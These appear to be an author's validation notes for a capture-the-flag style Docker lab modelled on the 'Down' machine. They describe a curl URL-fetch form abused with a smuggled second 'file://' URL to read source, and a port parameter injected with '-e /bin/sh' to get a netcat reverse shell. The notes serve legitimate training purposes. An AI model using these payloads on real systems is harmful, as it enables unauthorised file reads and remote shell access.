# Down — Lab author's validation notes

This file is for authors and post-solve review, not the learner-facing Challenge.

**Evidence:** https://0xdf.gitlab.io/2025/06/17/htb-down.html

## Recon
Browse port 80. The form sends `POST /index.php` with `url`; server executes actual `curl`. Normal HTTP URLs are fetched from the target.

## Source disclosure
The prefix check only checks whether URL begins `http://` or `https://`. Its string is then inserted in a shell command via `escapeshellcmd`, which is not argument quoting. A space can cause a second URL to be passed to curl, e.g. `http:// file:///proc/self/cwd/index.php`. The second `file://` target reads local source. Read PHP to discover `expertmode=tcp`.

## Parameter injection
`POST /index.php?expertmode=tcp` validates `intval(port)`, but invokes `nc -vz IP RAW_PORT`, passing extra arguments `-e /bin/sh` into actual netcat-traditional. Arrange a listener on an address reachable by the target and establish a www-data shell. The single User Flag is in `/home/www-data/user.txt`.

## Explicit limitations
No PSWM application/vault, aleks SSH or sudo/root stage exists in this initial Docker Lab. Do not claim a full Down boot-to-root recreation. Curl file disclosure already occurs as www-data and can obtain the User Flag directly; netcat command execution is an additional genuine learning objective, not an enforced prerequisite.
